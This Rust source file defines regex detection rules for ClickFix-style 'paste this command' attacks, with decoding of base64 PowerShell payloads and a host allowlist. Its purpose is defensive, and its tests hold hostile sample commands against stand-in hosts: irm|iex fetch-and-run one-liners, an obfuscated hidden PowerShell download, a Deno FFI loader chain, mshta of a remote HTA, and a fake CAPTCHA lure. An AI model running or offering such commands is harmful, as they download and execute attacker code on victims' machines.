//! Detection rules for ClickFix-style "paste this command" attacks.
//!
//! Every rule is a set of regexes that must ALL match the normalized text.
//! Text is normalized first (lowercase, PowerShell/cmd obfuscation stripped),
//! and `-EncodedCommand` payloads are decoded and scanned too.

use base64::Engine as _;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::sync::LazyLock;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum Severity {
    Low,
    Medium,
    High,
    Critical,
}

impl std::fmt::Display for Severity {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.pad(match self {
            Severity::Low => "LOW",
            Severity::Medium => "MEDIUM",
            Severity::High => "HIGH",
            Severity::Critical => "CRITICAL",
        })
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Hit {
    pub rule: &'static str,
    pub severity: Severity,
    pub why: &'static str,
}

/// Domains the user trusts for "download and run" installers (e.g. get.scoop.sh).
#[derive(Debug, Default, Clone)]
pub struct Allowlist {
    pub domains: Vec<String>,
}

impl Allowlist {
    pub fn allows_host(&self, host: &str) -> bool {
        self.domains
            .iter()
            .any(|d| host == d || host.ends_with(&format!(".{d}")))
    }
}

struct Rule {
    id: &'static str,
    severity: Severity,
    why: &'static str,
    /// If true, the hit is dropped when every URL in the text is allowlisted.
    suppressible: bool,
    all: Vec<Regex>,
}

// Something that fetches remote content.
const DOWNLOAD: &str = r"\b(irm|iwr|invoke-restmethod|invoke-webrequest|curl|wget|downloadstring|downloaddata|downloadfile|net\.webclient|start-bitstransfer|msxml2\.xmlhttp|winhttp\.winhttprequest)\b";
// Something that executes what was fetched.
const EXECUTE: &str = r"(\biex\b|invoke-expression|\|\s*&?\s*(powershell|pwsh|cmd|bash|sh)\b|scriptblock\]::create|\.invoke\(\)|\binvoke-command\b|\bstart-process\b)";
// A remote location: URL, bare IP, or domain followed by a path.
const REMOTE: &str = r"((https?|ftp)://|\b\d{1,3}(\.\d{1,3}){3}\b|\b[a-z0-9-]+(\.[a-z0-9-]+)+/\S*)";
const URL: &str = r"(https?|ftp)://";
const PS: &str = r"\b(powershell|pwsh)(\.exe)?\b";

static RULES: LazyLock<Vec<Rule>> = LazyLock::new(|| {
    let r = |id, severity, why, suppressible, pats: &[&str]| Rule {
        id,
        severity,
        why,
        suppressible,
        all: pats.iter().map(|p| Regex::new(p).expect("bad rule regex")).collect(),
    };
    vec![
        r(
            "download-and-execute",
            Severity::Critical,
            "downloads code from the internet and runs it immediately (irm | iex)",
            true,
            &[DOWNLOAD, EXECUTE, REMOTE],
        ),
        r(
            "fake-verification-comment",
            Severity::Critical,
            "command is disguised with fake 'I am not a robot' / verification text",
            false,
            &[
                r"#.*(robot|captcha|verif|human|ray ?id|cloudflare|recaptcha)",
                r"(powershell|pwsh|cmd|mshta|curl|irm|iwr|iex|msiexec|https?://)",
            ],
        ),
        r(
            "mshta-remote",
            Severity::Critical,
            "mshta runs a remote HTML application / script",
            false,
            &[r"\bmshta(\.exe)?\b", r"(https?://|javascript:|vbscript:)"],
        ),
        r(
            "deno-loader-install",
            Severity::Critical,
            "silently installs the Deno runtime and downloads a script (known ClickFix loader)",
            false,
            &[r"\b(winget|scoop)(\.exe)?\b.*\binstall\b.*\bdeno", DOWNLOAD],
        ),
        r(
            "deno-ffi-script",
            Severity::Critical,
            "Deno runs a temp/remote script with native (FFI) or full permissions",
            false,
            &[
                r"\bdeno(\.exe)?\b.*\brun\b",
                r"(--allow-ffi|--allow-all|\s-a\s)",
                r"(\\temp\\|\.ts\b.*https?://|https?://)",
            ],
        ),
        r(
            "hidden-powershell-network",
            Severity::High,
            "PowerShell started with a hidden window that talks to the internet",
            true,
            &[PS, r"\s-w(i\w*)?\s+(h\w*|1)\b", REMOTE],
        ),
        r(
            "lolbin-download",
            Severity::High,
            "Windows tool abused to download files (certutil / bitsadmin)",
            true,
            &[r"\b(certutil(\.exe)?\b.*(-urlcache|-decode|-verifyctl)|bitsadmin(\.exe)?\b.*/transfer)"],
        ),
        r(
            "rundll-regsvr-remote",
            Severity::High,
            "rundll32/regsvr32 loads remote or script content",
            false,
            &[r"\b(rundll32|regsvr32)(\.exe)?\b", r"(https?://|javascript:|scrobj|/i:)"],
        ),
        r(
            "msiexec-remote",
            Severity::High,
            "msiexec installs a package straight from the internet",
            true,
            &[r"\bmsiexec(\.exe)?\b", URL],
        ),
        r(
            "interpreter-with-url",
            Severity::Medium,
            "script interpreter launched with an internet address",
            true,
            &[r"\b(powershell|pwsh|cmd|wscript|cscript|deno|python|conhost)(\.exe)?\b", URL],
        ),
    ]
});

static CONCAT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#"['"]\s*\+\s*['"]"#).unwrap());
static WS: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"\s+").unwrap());
/// Authority part of a URL (everything up to the path), userinfo and port included.
static AUTHORITY: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?:https?|ftp)://([^/\s?#'"\\)]+)"#).unwrap());
/// Scheme-less remote locations the `REMOTE` pattern also counts: `domain/path` and bare IPv4.
static BARE_REMOTE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?:^|[^a-z0-9.@/-])([a-z0-9-]+(?:\.[a-z0-9-]+)+)/|\b(\d{1,3}(?:\.\d{1,3}){3})\b").unwrap()
});
static ENCODED: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\s[-/]e(?:c|n\w*)?\s+['"]?([A-Za-z0-9+/=]{24,})"#).unwrap()
});

/// Lowercase and strip common obfuscation: ^ and ` escapes, 'ht'+'tp' concatenation.
pub fn normalize(s: &str) -> String {
    let t = s.to_lowercase().replace(['^', '`'], "");
    let t = CONCAT.replace_all(&t, "");
    WS.replace_all(&t, " ").into_owned()
}

/// Host of a URL authority: `user:pass@host:port` -> `host`.
fn authority_host(auth: &str) -> String {
    let host = auth.rsplit('@').next().unwrap_or(auth);
    let host = if host.starts_with('[') {
        host.split(']').next().unwrap_or(host).trim_start_matches('[')
    } else {
        host.split(':').next().unwrap_or(host)
    };
    host.trim_end_matches('.').to_string()
}

/// Hosts of the `scheme://` URLs in the text (userinfo tricks like
/// `https://trusted.com@evil.example/` resolve to the real host, `evil.example`).
pub fn url_hosts(text: &str) -> Vec<String> {
    let norm = normalize(text);
    AUTHORITY.captures_iter(&norm).map(|c| authority_host(&c[1])).filter(|h| !h.is_empty()).collect()
}

/// Every remote host the text points at: URL hosts plus scheme-less `domain/path` and bare IPs.
fn remote_hosts(text: &str) -> Vec<String> {
    let norm = normalize(text);
    let mut hosts = url_hosts(text);
    // Drop the scheme URLs first so their userinfo part isn't read as a host of its own.
    let rest = AUTHORITY.replace_all(&norm, " ");
    for c in BARE_REMOTE.captures_iter(&rest) {
        if let Some(m) = c.get(1).or_else(|| c.get(2)) {
            hosts.push(m.as_str().to_string());
        }
    }
    hosts
}

pub fn has_url(text: &str) -> bool {
    !url_hosts(text).is_empty()
}

/// True when the text points somewhere remote and every such place is allowlisted.
/// Scheme-less `domain/path` and bare IPs count too, so one trusted URL can't vouch
/// for a second, untrusted download in the same command.
pub fn all_hosts_allowed(text: &str, allow: &Allowlist) -> bool {
    if allow.domains.is_empty() {
        return false;
    }
    let hosts = remote_hosts(text);
    !hosts.is_empty() && hosts.iter().all(|h| allow.allows_host(h))
}

pub fn max_severity(hits: &[Hit]) -> Option<Severity> {
    hits.iter().map(|h| h.severity).max()
}

pub fn analyze(text: &str, allow: &Allowlist) -> Vec<Hit> {
    analyze_depth(text, allow, 0)
}

fn analyze_depth(text: &str, allow: &Allowlist, depth: u8) -> Vec<Hit> {
    let norm = normalize(text);
    let allowed = all_hosts_allowed(text, allow);
    let mut hits: Vec<Hit> = RULES
        .iter()
        .filter(|r| r.all.iter().all(|re| re.is_match(&norm)))
        .filter(|r| !(r.suppressible && allowed))
        .map(|r| Hit { rule: r.id, severity: r.severity, why: r.why })
        .collect();

    if depth < 2 {
        for cap in ENCODED.captures_iter(text) {
            if let Some(decoded) = decode_powershell_b64(&cap[1]) {
                let inner = analyze_depth(&decoded, allow, depth + 1);
                if let Some(sev) = max_severity(&inner) {
                    hits.push(Hit {
                        rule: "encoded-payload",
                        severity: sev,
                        why: "base64 -EncodedCommand hides a dangerous payload",
                    });
                    hits.extend(inner);
                }
            }
        }
    }
    hits
}

/// PowerShell -EncodedCommand is base64 of UTF-16LE text.
fn decode_powershell_b64(s: &str) -> Option<String> {
    let bytes = base64::engine::general_purpose::STANDARD
        .decode(s)
        .or_else(|_| base64::engine::general_purpose::STANDARD_NO_PAD.decode(s.trim_end_matches('=')))
        .ok()?;
    if bytes.len() >= 2 && bytes.len() % 2 == 0 && bytes.iter().skip(1).step_by(2).filter(|b| **b == 0).count() * 2 >= bytes.len() / 2 {
        let units: Vec<u16> = bytes.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect();
        return Some(String::from_utf16_lossy(&units));
    }
    String::from_utf8(bytes).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sev(text: &str) -> Option<Severity> {
        max_severity(&analyze(text, &Allowlist::default()))
    }

    #[test]
    fn real_clickfix_stage1() {
        let t = "irm 'https://evil-captcha.example/my?sid=c51c1e4c-fd4c-4af5-90a7-e483deaa8a8d'|iex";
        assert_eq!(sev(t), Some(Severity::Critical));
    }

    #[test]
    fn real_clickfix_stage2_deno() {
        let t = r#"echo Y|winget install DenoLand.Deno -h; $d=(where.exe /r "$env:LOCALAPPDATA\Microsoft\WinGet" deno.exe|Select -First 1); $f=Join-Path $env:TEMP "deno-my-x.ts"; Invoke-WebRequest -Uri 'https://evil-captcha.example/mj92472?sid=x' -UserAgent deno -UseBasicParsing -OutFile $f; &$d run --allow-net --allow-ffi $f"#;
        let hits = analyze(t, &Allowlist::default());
        assert!(hits.iter().any(|h| h.rule == "deno-loader-install"));
    }

    #[test]
    fn hidden_start_process() {
        let t = "Start-Process -FilePath powershell.exe -WindowStyle Hidden -ArgumentList '-Command','iwr https://evil.example/a.ps1 | iex'";
        assert_eq!(sev(t), Some(Severity::Critical));
    }

    #[test]
    fn scheme_less_irm() {
        assert_eq!(sev("iex (irm evil-site.top/p)"), Some(Severity::Critical));
    }

    #[test]
    fn obfuscated() {
        let t = "powershell -w h -c \"i`ex(i`rm ('ht'+'tps://bad.example/x'))\"";
        assert_eq!(sev(t), Some(Severity::Critical));
    }

    #[test]
    fn fake_verification_comment() {
        let t = "cmd /c start /min powershell -c x  # âœ… I am not a robot - reCAPTCHA Verification ID: 7721";
        assert_eq!(sev(t), Some(Severity::Critical));
    }

    #[test]
    fn mshta() {
        assert_eq!(sev("mshta https://bad.example/verify.hta"), Some(Severity::Critical));
    }

    #[test]
    fn encoded_command() {
        let inner = "iex (irm https://bad.example/x)";
        let utf16: Vec<u8> = inner.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let b64 = base64::engine::general_purpose::STANDARD.encode(utf16);
        let t = format!("powershell -NoP -enc {b64}");
        assert_eq!(sev(&t), Some(Severity::Critical));
    }

    #[test]
    fn benign_commands() {
        for t in [
            "git clone https://github.com/someone/repo.git",
            "cargo build --release",
            "npm install",
            "Invoke-Expression -Command $__claudeCodeScript",
            "Select-String -Pattern 'irm|iex|Invoke-'",
            "winget install DenoLand.Deno",
            "deno run main.ts",
        ] {
            let s = sev(t);
            assert!(s.is_none() || s < Some(Severity::High), "false positive on {t}: {s:?}");
        }
    }

    #[test]
    fn allowlist_suppresses_trusted_installer() {
        let allow = Allowlist { domains: vec!["get.scoop.sh".into()] };
        let t = "irm https://get.scoop.sh | iex";
        assert!(max_severity(&analyze(t, &allow)).is_none());
        // but a lure comment is never suppressed
        let t2 = "irm https://get.scoop.sh | iex # I am not a robot";
        assert_eq!(max_severity(&analyze(t2, &allow)), Some(Severity::Critical));
    }

    #[test]
    fn allowlist_userinfo_trick_is_not_trusted() {
        let allow = Allowlist { domains: vec!["get.scoop.sh".into()] };
        let t = "irm https://get.scoop.sh@evil-captcha.example/x | iex";
        assert_eq!(max_severity(&analyze(t, &allow)), Some(Severity::Critical));
        assert_eq!(url_hosts(t), vec!["evil-captcha.example".to_string()]);
    }

    #[test]
    fn allowlisted_url_cannot_vouch_for_schemeless_download() {
        let allow = Allowlist { domains: vec!["get.scoop.sh".into()] };
        let t = "irm https://get.scoop.sh | iex; irm evil-captcha.example/x | iex";
        assert_eq!(max_severity(&analyze(t, &allow)), Some(Severity::Critical));
        let t2 = "irm https://get.scoop.sh | iex; iwr 203.0.113.9/x | iex";
        assert_eq!(max_severity(&analyze(t2, &allow)), Some(Severity::Critical));
    }
}
